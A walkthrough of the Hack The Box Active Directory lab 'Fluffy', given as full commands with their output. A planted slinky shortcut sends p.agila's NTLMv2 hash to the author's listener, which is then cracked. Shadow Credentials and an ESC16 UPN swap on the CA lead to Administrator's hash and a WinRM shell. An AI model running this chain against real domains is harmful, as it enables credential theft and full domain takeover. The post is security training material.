---
title: "Fluffy 🐕"
date: 2026-12-15
summary: "An easy-difficulty Active Directory lab where a slinky shortcut on a writable share captures a crackable hash, GenericAll and GenericWrite lead to Shadow Credentials on ca_svc, and ESC16 on the CA lets that account get a certificate that authenticates as the domain Administrator."
platforms: ["Hack The Box"]
tags: ["Active Directory"]
difficulty: "Easy"
cover:
  image: "images/machine-card.png"
  alt: "Fluffy machine card"
  hidden: true
---

In this walkthrough, we will be compromising Fluffy, an easy-difficulty Active Directory machine from Hack The Box. The engagement starts with VPN access to a single domain controller and credentials for `j.fleischman`, who can write to the `IT` share. A shortcut planted there with NetExec's slinky module captures a hash for `p.agila`, and john cracks it. `p.agila`'s group has `GenericAll` over the Service Accounts group, so `p.agila` joins it. That group has `GenericWrite` over `ca_svc`, and Shadow Credentials turns that into `ca_svc`'s NT hash. Certipy flags the CA with ESC16: it leaves the requesting account's SID out of every certificate it issues. We change `ca_svc`'s UPN to `administrator`, request a certificate as `ca_svc`, and use it to authenticate as the domain Administrator, whose NT hash gives us a shell on the domain controller.

![Fluffy machine card](images/machine-card.png)

Created by: [ruycr4ft & kavigihan](https://app.hackthebox.com/machines/Fluffy)

Let's get started.

## Objective

This is an "assumed breach" lab. Below are the starting credentials:

**Starting Credentials**

```
j.fleischman:J0elTHEM4n1990!
```

## Scope

**Target:** `10.129.232.88`

## RustScan

We start with RustScan to find the open ports quickly. It hands them straight to Nmap, which identifies service versions with `-sV` and runs the default script set with `-sC` to pull banners, certificates, and other details.

```
rustscan -a 10.129.232.88 -- -sC -sV
```

```
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-12-15 10:28:47Z)
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Issuer: commonName=fluffy-DC01-CA/domainComponent=fluffy
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-04-30T16:09:59
| Not valid after:  2106-04-30T16:09:59
| MD5:     f5e3 ec00 5fd1 2a95 a76b 2fd6 4726 4d67
| SHA-1:   6867 9230 5123 dcf1 9352 e081 4148 7fef 13c7 6c0a
| SHA-256: a90d f4d0 6fe1 9052 822e 708e 65e8 2c70 24d5 8ef7 692a b346 da07 47d5 d81f 36ee
|_ssl-date: 2026-12-15T10:29:57+00:00; +7h00m00s from scanner time.
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-15T10:29:58+00:00; +7h00m00s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Issuer: commonName=fluffy-DC01-CA/domainComponent=fluffy
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-04-30T16:09:59
| Not valid after:  2106-04-30T16:09:59
| MD5:     f5e3 ec00 5fd1 2a95 a76b 2fd6 4726 4d67
| SHA-1:   6867 9230 5123 dcf1 9352 e081 4148 7fef 13c7 6c0a
| SHA-256: a90d f4d0 6fe1 9052 822e 708e 65e8 2c70 24d5 8ef7 692a b346 da07 47d5 d81f 36ee
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-15T10:29:57+00:00; +7h00m00s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Issuer: commonName=fluffy-DC01-CA/domainComponent=fluffy
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-04-30T16:09:59
| Not valid after:  2106-04-30T16:09:59
| MD5:     f5e3 ec00 5fd1 2a95 a76b 2fd6 4726 4d67
| SHA-1:   6867 9230 5123 dcf1 9352 e081 4148 7fef 13c7 6c0a
| SHA-256: a90d f4d0 6fe1 9052 822e 708e 65e8 2c70 24d5 8ef7 692a b346 da07 47d5 d81f 36ee
3269/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-15T10:29:58+00:00; +7h00m00s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Issuer: commonName=fluffy-DC01-CA/domainComponent=fluffy
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-04-30T16:09:59
| Not valid after:  2106-04-30T16:09:59
| MD5:     f5e3 ec00 5fd1 2a95 a76b 2fd6 4726 4d67
| SHA-1:   6867 9230 5123 dcf1 9352 e081 4148 7fef 13c7 6c0a
| SHA-256: a90d f4d0 6fe1 9052 822e 708e 65e8 2c70 24d5 8ef7 692a b346 da07 47d5 d81f 36ee
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
49667/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49689/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
49690/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49696/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49712/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49725/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49747/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Standard domain controller ports across the board. DNS on 53, Kerberos on 88, LDAP on 389, LDAPS on 636, the global catalog on 3268 and 3269, SMB on 445, and WinRM on 5985. The LDAP banner gives us the domain as `fluffy.htb` and the LDAP certificate names the host `DC01.fluffy.htb`, so we add both to `/etc/hosts` before continuing.

The `ssl-date` lines also put the DC's clock seven hours ahead of ours, and Kerberos refuses requests from a client whose clock is more than five minutes off by default. We turn off Kali's automatic time sync with `timedatectl`, so it can't set the clock back, then set Kali's clock from the DC with ntpdate.

```
sudo timedatectl set-ntp off

sudo ntpdate 10.129.232.88
```

```
[sudo] password for kali: 
2026-12-16 02:42:26.218801 (-0500) +25199.826213 +/- 0.119123 10.129.232.88 s1 no-leap
CLOCK: time stepped by 25199.826213
```

## SMB Enumeration

We test the starting credentials over SMB and list the shares.

```
nxc smb 10.129.232.88 -u 'j.fleischman' -p 'J0elTHEM4n1990!' --shares
```

```
SMB         10.129.232.88   445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.88   445    DC01             [+] fluffy.htb\j.fleischman:J0elTHEM4n1990! 
SMB         10.129.232.88   445    DC01             [*] Enumerated shares
SMB         10.129.232.88   445    DC01             Share           Permissions     Remark
SMB         10.129.232.88   445    DC01             -----           -----------     ------
SMB         10.129.232.88   445    DC01             ADMIN$                          Remote Admin
SMB         10.129.232.88   445    DC01             C$                              Default share
SMB         10.129.232.88   445    DC01             IPC$            READ            Remote IPC
SMB         10.129.232.88   445    DC01             IT              READ,WRITE      
SMB         10.129.232.88   445    DC01             NETLOGON        READ            Logon server share 
SMB         10.129.232.88   445    DC01             SYSVOL          READ            Logon server share
```

![j.fleischman SMB access](images/j-fleischman-shares.png)

*Validating j.fleischman credentials with NetExec*

The credentials work. Alongside the default shares, `j.fleischman` has READ,WRITE on a share called `IT`, so we connect to it with smbclient.

```
smbclient //10.129.232.88/'IT' -U 'fluffy.htb\j.fleischman%J0elTHEM4n1990!'
```

```
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Wed Dec 16 02:45:36 2026
  ..                                  D        0  Wed Dec 16 02:45:36 2026
  Everything-1.4.1.1026.x64           D        0  Fri Apr 18 11:08:44 2025
  Everything-1.4.1.1026.x64.zip       A  1827464  Fri Apr 18 11:04:05 2025
  KeePass-2.58                        D        0  Fri Apr 18 11:08:38 2025
  KeePass-2.58.zip                    A  3225346  Fri Apr 18 11:03:17 2025
  Upgrade_Notice.pdf                  A   169963  Sat May 17 10:31:07 2025

                5842943 blocks of size 4096. 1986071 blocks available
smb: \> get Upgrade_Notice.pdf
getting file \Upgrade_Notice.pdf of size 169963 as Upgrade_Notice.pdf (198.8 KiloBytes/sec) (average 198.8 KiloBytes/sec)
smb: \> 
```

![smbclient session on IT](images/smbclient-it.png)

*smbclient listing the IT share, with Upgrade_Notice.pdf beside the Everything and KeePass zips, and downloading the notice*

`IT` holds zip files for Everything and KeePass, each with a folder of the same name beside it, and `Upgrade_Notice.pdf`, which we download with `get`.

The notice is a patch announcement for the IT department, and its table of recent vulnerabilities puts CVE-2025-24996 and CVE-2025-24071 at the top, both marked Critical.

![Upgrade notice CVE list](images/upgrade-notice.png)

*Upgrade_Notice.pdf's table of recent vulnerabilities, with CVE-2025-24996 and CVE-2025-24071 marked Critical*

Both trick Windows into authenticating to a host an attacker chooses, which hands that host the user's NTLMv2 hash. CVE-2025-24071 does it through a `.library-ms` file: Windows Explorer connects to the host the file names as soon as the file comes out of a ZIP or RAR archive. `IT` is a share we can write to, and NetExec's slinky module gets the same result with an ordinary shortcut, no CVE needed.

## Access as p.agila

slinky authenticates to the share and writes the shortcut there itself. The shortcut's icon points at a UNC path on our host, so when Explorer displays the folder, it fetches the icon over SMB and authenticates as whoever is viewing it. By default slinky writes to every writable share, so `SHARES` limits it to `IT`.

We start Responder on the tunnel interface.

```
sudo responder -I tun0
```

With Responder listening, we run slinky against DC01 as `j.fleischman`.

```
nxc smb 10.129.232.88 -u 'j.fleischman' -p 'J0elTHEM4n1990!' -M slinky -o SERVER=10.10.15.34 NAME=0xB1rd SHARES=IT
```

```
SMB         10.129.232.88   445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.88   445    DC01             [+] fluffy.htb\j.fleischman:J0elTHEM4n1990! 
SMB         10.129.232.88   445    DC01             [*] Enumerated shares
SMB         10.129.232.88   445    DC01             Share           Permissions     Remark
SMB         10.129.232.88   445    DC01             -----           -----------     ------
SMB         10.129.232.88   445    DC01             ADMIN$                          Remote Admin
SMB         10.129.232.88   445    DC01             C$                              Default share
SMB         10.129.232.88   445    DC01             IPC$            READ            Remote IPC
SMB         10.129.232.88   445    DC01             IT              READ,WRITE      
SMB         10.129.232.88   445    DC01             NETLOGON        READ            Logon server share 
SMB         10.129.232.88   445    DC01             SYSVOL          READ            Logon server share 
SLINKY      10.129.232.88   445    DC01             [+] Found writable share: IT
SLINKY      10.129.232.88   445    DC01             [+] Created LNK file on the IT share
```

![slinky writing the shortcut to IT](images/slinky-it.png)

*NetExec's slinky module creating the 0xB1rd shortcut on the IT share*

The shortcut lands on `IT`, and Responder catches the NTLMv2 hash of `p.agila`.

```
[SMB] NTLMv2-SSP Client   : 10.129.232.88
[SMB] NTLMv2-SSP Username : FLUFFY\p.agila
[SMB] NTLMv2-SSP Hash     : p.agila::FLUFFY:9f96854288747ff3:8954AFC08895BC5CEF6C62200A13FACD:010100000000000000C7829B598CDD0133515B5D97319BBC00000000020008005A0043005200490001001E00570049004E002D00380053005800520037004E00450039004A003200430004003400570049004E002D00380053005800520037004E00450039004A00320043002E005A004300520049002E004C004F00430041004C00030014005A004300520049002E004C004F00430041004C00050014005A004300520049002E004C004F00430041004C000700080000C7829B598CDD0106000400020000000800300030000000000000000100000000200000E5F8D1862D1E7CD92F37B5BFB65072F319858B831C8065C9D0759603D90C740E0A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310035002E00330034000000000000000000
```

![Responder capturing the p.agila hash](images/responder-p-agila.png)

*Responder catching the NTLMv2 hash for FLUFFY\p.agila*

We save the hash to `p_agila_hash.txt` and crack it with john.

```
john p_agila_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 6 OpenMP threads
Note: Passwords longer than 85 [worst case UTF-8] to 256 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
prometheusx-303  (p.agila)     
1g 0:00:00:00 DONE (2026-12-15 19:54) 1.190g/s 5379Kp/s 5379Kc/s 5379KC/s proretriever..prod5214
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed
```

![john cracking the p.agila hash](images/john-p-agila.png)

*john recovering prometheusx-303 from the p.agila NTLMv2 hash*

Cracked. We validate the password with NetExec.

```
nxc smb 10.129.232.88 -u 'p.agila' -p 'prometheusx-303' --shares
```

```
SMB         10.129.232.88   445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.88   445    DC01             [+] fluffy.htb\p.agila:prometheusx-303 
SMB         10.129.232.88   445    DC01             [*] Enumerated shares
SMB         10.129.232.88   445    DC01             Share           Permissions     Remark
SMB         10.129.232.88   445    DC01             -----           -----------     ------
SMB         10.129.232.88   445    DC01             ADMIN$                          Remote Admin
SMB         10.129.232.88   445    DC01             C$                              Default share
SMB         10.129.232.88   445    DC01             IPC$            READ            Remote IPC
SMB         10.129.232.88   445    DC01             IT              READ,WRITE      
SMB         10.129.232.88   445    DC01             NETLOGON        READ            Logon server share 
SMB         10.129.232.88   445    DC01             SYSVOL          READ            Logon server share
```

![p.agila SMB access](images/p-agila-shares.png)

*Validating p.agila credentials with NetExec*

The password works, with the same share access as `j.fleischman`.

## BloodHound Enumeration

With `p.agila`'s credentials, we collect BloodHound data. We point NetExec at the DC for DNS with `--dns-server` so the collector can resolve the domain records it asks for.

```
nxc ldap 10.129.232.88 -u 'p.agila' -p 'prometheusx-303' --bloodhound --collection All --dns-server 10.129.232.88
```

```
LDAP        10.129.232.88   389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:None) (channel binding:Never) 
LDAP        10.129.232.88   389    DC01             [+] fluffy.htb\p.agila:prometheusx-303 
LDAP        10.129.232.88   389    DC01             Resolved collection methods: psremote, group, acl, trusts, container, session, rdp, dcom, objectprops, localadmin
LDAP        10.129.232.88   389    DC01             Done in 0M 21S
LDAP        10.129.232.88   389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.129.232.88_2026-12-15_060924_bloodhound.zip
```

We import the data, and BloodHound shows `p.agila` as a member of Service Account Managers.

![BloodHound p.agila groups](images/bloodhound-p-agila-groups.png)

*BloodHound showing p.agila membership in Service Account Managers*

That group holds `GenericAll` over the Service Accounts group.

![BloodHound GenericAll](images/bloodhound-genericall.png)

*BloodHound GenericAll: Service Account Managers over Service Accounts*

## Access as ca_svc

`GenericAll` is full control of the group, which includes changing who is in it, so `p.agila` can add itself.

```
net rpc group addmem 'SERVICE ACCOUNTS' 'p.agila' -U 'fluffy.htb'/'p.agila'%'prometheusx-303' -S '10.129.232.88'
```

The command returns silently, so we check `p.agila`'s groups. bloodyAD works with Active Directory objects from the command line, and `get membership` lists the groups an account belongs to.

```
bloodyad --host 10.129.232.88 -d fluffy.htb -u p.agila -p 'prometheusx-303' get membership p.agila
```

```

distinguishedName: CN=Users,CN=Builtin,DC=fluffy,DC=htb
objectSid: S-1-5-32-545
sAMAccountName: Users

distinguishedName: CN=Domain Users,CN=Users,DC=fluffy,DC=htb
objectSid: S-1-5-21-497550768-2797716248-2627064577-513
sAMAccountName: Domain Users

distinguishedName: CN=Service Account Managers,CN=Users,DC=fluffy,DC=htb
objectSid: S-1-5-21-497550768-2797716248-2627064577-1604
sAMAccountName: Service Account Managers

distinguishedName: CN=Service Accounts,CN=Users,DC=fluffy,DC=htb
objectSid: S-1-5-21-497550768-2797716248-2627064577-1607
sAMAccountName: Service Accounts
```

![p.agila group membership](images/bloodyad-membership.png)

*bloodyAD listing p.agila's groups, now including Service Accounts*

`p.agila` is now in Service Accounts. BloodHound shows that group holding `GenericWrite` over three accounts: `ca_svc`, `ldap_svc`, and `winrm_svc`.

![BloodHound GenericWrite](images/bloodhound-genericwrite.png)

*BloodHound GenericWrite: Service Accounts over ca_svc, ldap_svc, and winrm_svc*

BloodHound marks `ca_svc` as high value, so we start there. `GenericWrite` does not allow a password reset, only attribute writes.

Shadow Credentials uses that write to add a public key we generate to `ca_svc`'s `msDS-KeyCredentialLink` attribute, which lists the keys an account can sign in with in place of a password. We then authenticate as `ca_svc` over PKINIT, the Kerberos extension that lets a certificate stand in for a password, using the matching private key. Certipy's `shadow auto` runs both steps and then puts the attribute back the way it found it.

```
certipy-ad shadow auto -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -account 'ca_svc'
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: FLUFFY.HTB.
[!] Use -debug to print a stacktrace
[*] Targeting user 'ca_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '810c69df74db40fc941926a45b3153bf'
[*] Adding Key Credential with device ID '810c69df74db40fc941926a45b3153bf' to the Key Credentials for 'ca_svc'
[*] Successfully added Key Credential with device ID '810c69df74db40fc941926a45b3153bf' to the Key Credentials for 'ca_svc'
[*] Authenticating as 'ca_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'ca_svc@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ca_svc.ccache'
[*] Wrote credential cache to 'ca_svc.ccache'
[*] Trying to retrieve NT hash for 'ca_svc'
[*] Restoring the old Key Credentials for 'ca_svc'
[*] Successfully restored the old Key Credentials for 'ca_svc'
[*] NT hash for 'ca_svc': ca0f4f9e9eb8a092addf53bb03fc98c8
```

![Certipy shadow auto against ca_svc](images/certipy-shadow-ca-svc.png)

*Certipy adding a Key Credential to ca_svc, authenticating with it, and recovering the NT hash*

Certipy warns that it cannot resolve `FLUFFY.HTB` and carries on. That gives us `ca_svc`'s NT hash. Certipy gets that hash by requesting a Kerberos ticket to itself and reading the credential blob out of the ticket's PAC.

## Certipy Enumeration

BloodHound shows `ca_svc` in Cert Publishers, and in Service Accounts as well.

![BloodHound ca_svc groups](images/bloodhound-ca-svc-groups.png)

*BloodHound showing ca_svc membership in Cert Publishers and Service Accounts*

We run Certipy as `ca_svc` to look for weaknesses in AD CS.

```
certipy-ad find -u 'ca_svc' -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' -dc-ip '10.129.232.88' -stdout -vulnerable
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'fluffy-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'fluffy-DC01-CA'
[*] Checking web enrollment for CA 'fluffy-DC01-CA' @ 'DC01.fluffy.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb
    Certificate Serial Number           : 3150FA7E60CE28AD4DAE41A1B61D8874
    Certificate Validity Start          : 2025-04-17 16:00:16+00:00
    Certificate Validity End            : 3024-04-17 16:12:16+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
    Permissions
      Owner                             : FLUFFY.HTB\Administrators
      Access Rights
        ManageCa                        : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        ManageCertificates              : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        Enroll                          : FLUFFY.HTB\Cert Publishers
                                          FLUFFY.HTB\Administrators
        Read                            : FLUFFY.HTB\Administrators
    [!] Vulnerabilities
      ESC16                             : Security Extension is disabled.
    [*] Remarks
      ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
Certificate Templates                   : [!] Could not find any certificate templates
```

![Certipy flagging ESC16](images/certipy-esc16.png)

*Certipy find flagging ESC16 on fluffy-DC01-CA, with the SID extension under Disabled Extensions and Enroll held by Cert Publishers*

Certipy reports no vulnerable templates, but it flags the CA itself with ESC16. The Disabled Extensions line lists `1.3.6.1.4.1.311.25.2`, the extension that records the requesting account's SID (security identifier) in each certificate. Cert Publishers holds `Enroll` on the CA, so `ca_svc` can request certificates from it.

## Access as Administrator

ESC16 means the CA leaves that SID extension out of every certificate it issues, and a domain controller uses the SID to tie a certificate to one account. Without it, a domain controller falls back to the UPN (user principal name), the account's sign-in name, which the certificate also carries. A domain controller in full enforcement mode refuses such a certificate instead, so this only works against one that is not.

We change `ca_svc`'s UPN to `administrator` with Certipy's `account` command, so the next certificate `ca_svc` requests names `administrator`.

```
certipy-ad account -u ca_svc@fluffy.htb -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' -user ca_svc -upn administrator update -dc-ip 10.129.232.88
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : administrator
[*] Successfully updated 'ca_svc'
```

The update works because `ca_svc` is in Service Accounts, the group that holds `GenericWrite` over it. Reading the account back confirms the change.

```
certipy-ad account -u ca_svc@fluffy.htb -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' -user ca_svc read -dc-ip 10.129.232.88
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Reading attributes for 'ca_svc':
    cn                                  : certificate authority service
    distinguishedName                   : CN=certificate authority service,CN=Users,DC=fluffy,DC=htb
    name                                : certificate authority service
    objectSid                           : S-1-5-21-497550768-2797716248-2627064577-1103
    sAMAccountName                      : ca_svc
    servicePrincipalName                : ADCS/ca.fluffy.htb
    userPrincipalName                   : administrator
    userAccountControl                  : 66048
    whenCreated                         : 2025-04-17T16:07:50+00:00
    whenChanged                         : 2026-12-16T08:11:08+00:00
```

![ca_svc UPN set to administrator](images/ca-svc-upn.png)

*Certipy reading ca_svc back with its userPrincipalName set to administrator*

We request a certificate as `ca_svc` from the default `User` template, which issues certificates that can be used to log in.

```
certipy-ad req -u ca_svc -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' -dc-ip 10.129.232.88 -target dc01.fluffy.htb -ca fluffy-DC01-CA -template User
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 21
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

![Certipy requesting the certificate](images/certipy-req-administrator.png)

*Certipy requesting a User certificate as ca_svc, issued with the UPN administrator and no object SID*

The certificate carries the UPN `administrator` and no SID. Certipy suggests adding one with `-sid`, but leaving it out is the point.

Before using it, we set `ca_svc`'s UPN back. As long as `ca_svc` holds the UPN `administrator`, the domain controller matches the certificate to `ca_svc`. Once no account holds it, the domain controller looks for an account whose username is `administrator` instead, and that is the domain Administrator.

```
certipy-ad account -u ca_svc@fluffy.htb -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' -user ca_svc -upn ca_svc@fluffy.htb update -dc-ip 10.129.232.88
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : ca_svc@fluffy.htb
[*] Successfully updated 'ca_svc'
```

The certificate's UPN has no domain part, so `-domain` supplies it, and Certipy authenticates with the certificate over PKINIT.

```
certipy-ad auth -dc-ip 10.129.232.88 -pfx administrator.pfx -u administrator -domain fluffy.htb
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator'
[*] Using principal: 'administrator@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e
```

![Certipy authenticating as administrator](images/certipy-auth-administrator.png)

*Certipy setting ca_svc's UPN back, then authenticating with administrator.pfx as administrator@fluffy.htb and recovering the NT hash*

The domain controller maps the certificate to `administrator@fluffy.htb` and issues a TGT. Certipy recovers the domain Administrator's NT hash the same way it did `ca_svc`'s, `8da83a3fa618b6e3a00e93f676c92a6e`.

## Shell as Administrator (user.txt, root.txt)

We log in to DC01 over WinRM with `Administrator`'s NT hash.

```
evil-winrm -i 10.129.232.88 -u administrator -H '8da83a3fa618b6e3a00e93f676c92a6e'
```

We have a shell on the domain controller as the domain Administrator, so the domain is fully compromised. `user.txt` is on `winrm_svc`'s desktop, and `root.txt` is on the Administrator's desktop.

![user.txt and root.txt listed](images/user-root-flags.png)

*The Evil-WinRM session on DC01 as Administrator with user.txt listed on winrm_svc's desktop and root.txt listed on the Administrator's desktop*

## Final Thoughts

NetExec gave me trouble until I set Kali's clock from the DC, which ran seven hours ahead. I never took a shell as `winrm_svc`, since the Administrator session could read `user.txt` from its desktop.

A share one user can write to and another browses gives up their hashes. Service Account Managers held `GenericAll` over Service Accounts, and Service Accounts held `GenericWrite` over `ca_svc`. Object-level rights like these need auditing on a schedule rather than at build time. On the CA, the SID extension belongs back in every certificate, and domain controllers belong in full enforcement mode, so a changed UPN cannot turn one account's certificate into another's.

— 0xB1rd
